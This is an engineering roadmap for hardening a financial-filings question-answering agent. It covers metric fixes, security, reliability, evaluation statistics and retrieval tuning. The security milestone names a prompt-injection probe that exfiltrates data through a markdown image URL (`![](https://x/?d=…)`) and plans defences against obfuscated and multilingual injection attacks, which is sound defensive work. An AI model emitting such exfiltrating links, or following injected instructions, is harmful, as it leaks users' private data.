# Production hardening roadmap (M9–M14)

**Goal:** take the project from "works and is measured" to what an engineer with 3–5 years' experience would ship. That means:
- the numbers are trustworthy
- the attack surface is closed
- runs survive real concurrency and restarts
- retrieval is tuned with sound statistics
- data has a lifecycle
- the pipeline enforces all of it

Deployment is out of scope. Everything stays $0: free and open-source tools, the laptop GPU, and GitHub Actions.

**Source:** a code review on 2026-10-28 by four independent reviewers (retrieval/evals, agent/LLM, security, reliability). Every item below cites the code. The ones marked ✔ were reproduced by hand.

## What this changes about today's claims

Two published numbers are weaker than the README states. **Fixing them comes first, because everything else is measured with them.**

- **"Faithfulness 0.95" rests on a numeric verifier that checks only the number.** ✔
  - It *keeps* "Net income was $391.0 billion" when the cited fact is **revenue**, and "fell to $391.0B" when nothing fell.
  - It *removes* the correct "Apple's 10-K reports revenue of $391.0B", because it also tries to verify the digits in "10-K" and "Q3".
  - The calculator's "the input must appear in the evidence" check concatenates digits, so `1,035,383` passes against "391,035 and 383,285". ✔
- **hit@k is inflated for small values and blind for comparisons.**
  - The gold locator substring-matches formatted values. EPS 14.87 in a "millions" table becomes `"0"`, which matches almost any table. ✔
  - A comparison counts as a hit when only one company's evidence is retrieved.

The README will be corrected once M9 re-baselines.

---

## M9: Correctness of answers and of measurement (about 5 days)

| # | Change | Evidence | Done when |
|---|---|---|---|
| 9.1 | **Numeric verification rewrite:**<br>• extract only numbers with a unit, currency or percent context; skip form and period tokens<br>• match units against the fact's unit<br>• read sign and direction words (fell, declined)<br>• the claim's metric and period must agree with the fact's concept and `period_end`<br>• NLI with the numbers masked, as a second check | `answers/numbers.py:95-104`, `agent/verify.py:61-79` | An adversarial claim suite (wrong metric, wrong period, wrong direction, form tokens, scale) passes both ways |
| 9.2 | **Calculator input check** uses `extract_numbers()` values with scale handling, not concatenated digits | `tools/calculate.py:61,75` | The fabricated-input tests fail closed |
| 9.3 | **Structured output:**<br>• `response_format: json_schema` from Pydantic models (supported by Groq, Gemini-compatible and Ollama)<br>• one repair retry carrying the validation error<br>• handle `finish_reason=length` (retry with more tokens)<br>• drop the unused `answer` field | `llm/provider.py:91,200`, `nodes.py:141,367` | "Unparseable answer" rate is ~0 on the full eval |
| 9.4 | **Verification runtime:**<br>• NLI in `asyncio.to_thread`, batched<br>• reject when contradiction > entailment<br>• threshold calibrated on ~300 labelled claim/evidence pairs<br>• store the supporting window's char span in the citation | `agent/nli.py:42`, `nodes.py:391`, ADR-0010 | The event loop isn't blocked (a test with a concurrent request); the calibration is in ADR-0010 |
| 9.5 | **"Answers the question" check:** the computed value the question asks for must survive verification, else partial-answer status | `verify.py` (missing) | Calculation questions can't pass with only their input figures |
| 9.6 | **Gold locator:**<br>• numeric, row-level match on parsed table cells with a tolerance<br>• losses printed as `(1,234)` recognised<br>• per-locator evidence recall (all companies covered) | `evals/locate.py:42-44,66-68`, `metrics.py:213` | Locator unit tests for EPS, losses and comparisons |
| 9.7 | **Metric honesty:**<br>• errors count as wrong<br>• coverage-vs-accuracy reported next to faithfulness<br>• grade a structured final value, not any number in the prose<br>• comparisons check the direction<br>• cost per run = tokens × prices<br>• latency excludes cache hits | `evals/runner.py:338`, `numbers.py:80-84` | Re-baselined naive / hybrid / agent report |
| 9.8 | **Config hash** includes a corpus fingerprint: parser version, chunk set, embedding and reranker ids | `evals/runner.py:90-102` | Re-ingestion changes the hash |

**Exit:** all reports regenerated, README numbers replaced, a dated changelog of what moved and why.

## M10: Security hardening (about 4 days)

| # | Change | Evidence | Done when |
|---|---|---|---|
| 10.1 | **API keys get their own identity:**<br>• no longer act as their creator<br>• allowed only on `/mcp` and `/ask`<br>• `scopes` (read / ask) and `expires_at`<br>• rate limits on every MCP tool | `auth/principal.py:58-60,72-75` ✔ | A leak probe: a key can't read the creator's conversations or memories |
| 10.2 | **Login protection:**<br>• argon2 in `asyncio.to_thread`, capped by a semaphore<br>• a definer function `auth.hit_login_limit(ip, email_hash)` with progressive delay or lockout<br>• failures audited | `auth/router.py:47` ✔, `0011` | A brute-force test gets 429; concurrent logins don't stall SSE |
| 10.3 | **Exfiltration closed:**<br>• block `img` and non-`#cite-` links in the markdown renderers<br>• strip images and URLs in `check_output`<br>• CSP, nosniff, Referrer-Policy, frame-ancestors and HSTS headers in Next | `AnswerView.tsx`, `next.config.ts` ✔ | An injection probe with `![](https://x/?d=…)` renders nothing; a header test |
| 10.4 | **Run safety:**<br>• `running` is no longer resumable while it has a live lease (see 11.1)<br>• resume is rate-limited<br>• an advisory lock per run | `runner.py:41,150-168` | A double-resume test gets 409 |
| 10.5 | **Ownership and deletion:**<br>• analysts delete only their own notes (a DELETE-specific RLS policy)<br>• conversation delete cascades to runs, events, recorded responses and checkpoints | `notes/router.py:271`, `0009:44` | The spec rule is tested; a "forget conversation" test checks with the owner role |
| 10.6 | **Guard robustness:**<br>• NFKC, strip invisible (Cf) characters, casefold, fold confusable look-alikes<br>• decode and rescan base64<br>• add multilingual and obfuscated attack sets<br>• **add a second-layer local classifier** (`protectai/deberta-v3-base-prompt-injection-v2`, ONNX, free), measured on the held-out set | `agent/guards.py`, `notes/safety.py` | The security report shows rates for obfuscated and multilingual attacks and the classifier's lift |
| 10.7 | **Uploads:**<br>• reject request bodies over 2.1 MB in ASGI before parsing<br>• `%PDF-` magic bytes<br>• a page cap<br>• parse PDFs in the worker with time and memory limits | `notes/router.py:177`, `safety.py:365` | A zip-bomb or huge-PDF test is rejected without API memory growth |
| 10.8 | **Sessions:**<br>• Origin / `Sec-Fetch-Site` check on unsafe methods<br>• `__Host-` cookie<br>• idle timeout plus absolute expiry<br>• "log out everywhere"<br>• purge expired sessions | `auth/*` | CSRF and idle-timeout tests |
| 10.9 | **Smaller items:**<br>• open-redirect fix<br>• `hide_parameters=True`<br>• `audit_events` table (logins, keys, members, deletes, approvals)<br>• calc server content-length and socket timeout<br>• eval data scoped to a platform-operator flag<br>• invitations instead of silent adds | `LoginForm.tsx:10`, `db/engine.py`, `calc/server.py:32`, `review_router.py` | Each has a test |

**Exit:** the security report covers keys, login, exfiltration, obfuscation and deletion probes, with 0 leaks.

## M11: Runtime reliability (about 5 days)

| # | Change | Evidence | Done when |
|---|---|---|---|
| 11.1 | **Durable run execution:**<br>• runs become claimable work (`owner_id`, `lease_until`, heartbeat) picked up with `SKIP LOCKED`, the same pattern as jobs<br>• the API only creates runs and streams their events<br>• periodic sweeper<br>• SIGTERM marks runs interrupted and releases them<br>• conditional resume | `agent/runner.py` (in-process tasks), `app.py:51-55,122` | Kill a process mid-run: another instance resumes it; no duplicate drivers; two API replicas in Compose |
| 11.2 | **Capacity control:**<br>• global and per-tenant concurrent-run caps (429/503 + `Retry-After`) checked before the insert<br>• the checkpoint pool sized explicitly (today it is an accidental 4)<br>• an in-flight gauge | `app.py:105-110` ✔ | A load test shows graceful refusal, not 30 s `PoolTimeout`s |
| 11.3 | **One deadline end to end:**<br>• the run deadline goes to every LLM call (`asyncio.timeout`, httpx timeouts) and every tool<br>• no fallback once the budget is spent | `nodes.py:275`, `provider.py:108` | No run exceeds `max_seconds + grace` with providers stubbed slow |
| 11.4 | **Agent context management:**<br>• older tool results become stubs in the transcript; full text stays in evidence<br>• evidence deduplicated by ref<br>• budget each prompt's input size, not the cumulative total<br>• read-only tools run in parallel<br>• replan on tool errors and coverage gaps<br>• memories reach the answer step | `registry.py:23,99`, `nodes.py:227,298,332` | Tokens per question down measurably at equal accuracy |
| 11.5 | **LLM client:**<br>• circuit breaker per (provider, model), counting only server, timeout and connection errors<br>• cancellation is neutral<br>• token-bucket limiter per model, fed by rate-limit headers<br>• a run stays on one model; a switch is recorded<br>• provider kill switch without a restart | `llm/client.py:65,148-153,179` | Breaker and limiter tests; 429s drop under a concurrency test |
| 11.6 | **Database hygiene:**<br>• summarise outside the transaction, with a conditional upsert<br>• `statement_timeout`, `idle_in_transaction_session_timeout` and `lock_timeout` per role<br>• `application_name`<br>• readiness gets its own connection | `runner.py:107` + `memory/context.py:82`, `db/engine.py` ✔ | A pool-exhaustion test with a slow provider stays healthy |
| 11.7 | **Streaming:**<br>• SSE `: ping` every 15 s<br>• `X-Run-Id` header<br>• the client polls run status with backoff<br>• stream each verified claim as soon as it passes<br>• a separate stream-duration histogram | `agent/router.py:55`, `lib/sse.ts`, `metrics.py` | A disconnect test; time-to-first-claim measured |
| 11.8 | **Errors and readiness:**<br>• error codes, never raw exception text, go to clients<br>• readiness = DB + runner + not draining<br>• `/health/deps` reports degraded dependencies | `runner.py:280`, `health.py` | Tests |
| 11.9 | **Prompt versioning:** a hash of system prompts plus tool specs is recorded on every run and eval config; the gate compares against it | `nodes.py:62-99`, `agent_pipeline.py:33` | A prompt change shows up in reports |

## M12: Evaluation credibility (about 5 days)

| # | Change | Done when |
|---|---|---|
| 12.1 | **Golden v2:**<br>• 300–500 templated XBRL questions (free) across strata<br>• analyst phrasing (no "COSTCO WHOLESALE CORP /NEW")<br>• "future" questions generated relative to the corpus's latest filing<br>• a **frozen dev/test split**; tuning only on dev | Each stratum's CI ≤ ±10 pp |
| 12.2 | **Break circularity:**<br>• hand-check 40 numeric answers against printed filing tables<br>• the narrative generator and the judge come from a different model family than the answerer | Discrepancies documented |
| 12.3 | **Judge:**<br>• binary grading per key point (coverage %), with anchored examples<br>• calibrated on ~40 human-labelled narrative/team-note answers via the Review page (the owner's spot check, extended) | κ reported where the judge actually decides |
| 12.4 | **Statistics:**<br>• paired bootstrap and McNemar on per-question rows<br>• the decision rule in ADR-0006/0008 replaced (non-overlapping CIs is too blunt)<br>• a power check before a claim is made | Every comparison table shows Δ, a paired CI and p |
| 12.5 | **Agent trajectory metrics:**<br>• the right tool chosen<br>• steps vs minimum needed<br>• redundant calls<br>• fallback switches<br>• tokens and latency per question type | A trajectory section in the agent report |
| 12.6 | **CI gate:**<br>• absolute floors and per-type floors<br>• a nightly retrieval-tier paired test against main ($0, no LLM) | The gate fails on a seeded regression |
| 12.7 | **Online loop:** thumbs up/down plus reason on each answer, stored per tenant, feeding a review queue and new golden candidates | A feedback table and UI; a metrics counter |

## M13: Retrieval quality (about 4 days, measured with M12's paired tests)

| # | Change | Evidence |
|---|---|---|
| 13.1 | **Comparison decomposition always on** (split from synonym rewriting), with a per-company quota | `retriever.py:296`, `retrieval.yaml` (`rewrite: off`) ✔ |
| 13.2 | **Filters:**<br>• Q4 maps to the FY 10-K<br>• a year is accepted only with fiscal context and within corpus years<br>• relax the filters (section → period → year) instead of returning nothing | `filters.py:64,86,99`, `retriever.py:328` |
| 13.3 | **Chunking:**<br>• **token**-budgeted table pieces (≈350 tokens; today 1,600 chars ≈ 627 tokens, truncated at the 512-token limit)<br>• `label \| col: value` rows<br>• all row labels in the summary<br>• heading path in `embed_text`<br>• small-to-big expansion | `chunking.py:15,234`, `tables.py:512` |
| 13.4 | **Real BM25** (in-process `bm25s` over the prefiltered candidates, or ParadeDB `pg_search`), plus RRF retuning | `keyword.py:172` (`ts_rank_cd`, no IDF) |
| 13.5 | **GPU reranker** (bge-reranker-base / v2-m3 through onnxruntime-gpu), top 15 at 512 tokens; the BGE query-instruction prefix A/B tested | ADR-0008 (rejected for CPU latency only) |
| 13.6 | **XBRL:**<br>• derive Q4 = FY − 9M<br>• unit filter<br>• concept preference<br>• companyfacts refreshed daily (cache TTL) with one cache root | `xbrl/facts.py`, `pipeline.py:283`, `sec/client.py:63` |
| 13.7 | **Index:** a partial HNSW index per chunk strategy | `0005_corpus.py:125` |

## M14: Operability, data lifecycle and pipeline (about 4 days)

| # | Change | Evidence |
|---|---|---|
| 14.1 | **Retention / maintenance job** (daily, idempotent):<br>• checkpoints of finished runs<br>• events and recorded responses after N days<br>• `llm_calls` rolled up daily<br>• done jobs<br>• cache TTL<br>• expired sessions | Unbounded tables today |
| 14.2 | **`llm_calls`:** an index on `request_id`, and an RLS predicate rewritten so it can use the index | `runner.py:306`, `0003` ✔ |
| 14.3 | **Worker observability:**<br>• telemetry set up<br>• trace and request ids carried on jobs<br>• queue depth, age and failures on `/metrics`<br>• heartbeat-file health check<br>• structured log fields | `jobs/worker.py:282`, `logging.py` |
| 14.4 | **Jobs:**<br>• `PermanentError` (no retries)<br>• a release doesn't use up an attempt<br>• priority (notes before backfills)<br>• note status only "failed" on the final attempt | `pipeline.py:177`, `0006` |
| 14.5 | **SLOs:**<br>• availability, time to first event, p95 per question type<br>• Prometheus alert rules and a Grafana dashboard JSON in the observability profile | — |
| 14.6 | **Load test:** k6 or Locust with a fake LLM provider (system overhead) and a small real-provider run (true p50/p95) | No load test today |
| 14.7 | **CI and supply chain:**<br>• Playwright e2e against Compose<br>• web and calc image builds<br>• migration up → down → up<br>• coverage floor<br>• `pip-audit` / `npm audit`<br>• Trivy and an SBOM (syft)<br>• Dependabot<br>• actions pinned by SHA, images by digest | `ci.yml` |
| 14.8 | **Hygiene:**<br>• `Settings(extra="forbid")`<br>• worker grace setting inside Settings<br>• Compose resource limits<br>• `CREATE INDEX CONCURRENTLY` in migrations<br>• backup/restore drill script<br>• frontend `error.tsx` / `global-error.tsx`<br>• read-only root filesystem for api and worker (models baked in) | various |

## Order and why

1. **M9.** Every later decision is measured with these metrics, and the README makes claims that rest on them.
2. **M10, high items first** (10.1–10.4, about 1.5 days). These are cheap and serious; the rest of M10 follows.
3. **M11.** Concurrency and durability.
4. **M12, then M13.** Retrieval changes are only worth making once paired tests can show they help.
5. **M14.** Parts of 14.7 (CI) can run alongside any milestone.

**Total: about 27 working days for one engineer.** Each milestone gets its detailed plan, test-first tasks, a branch, and a re-run of the security report and evals.

## Deliberately not in scope
- Deployment, Kubernetes, managed services.
- Paid models or tools.
- Automatic memory extraction (ruled out by spec §10).
- Fine-tuning (that belongs to Project 2's gateway).
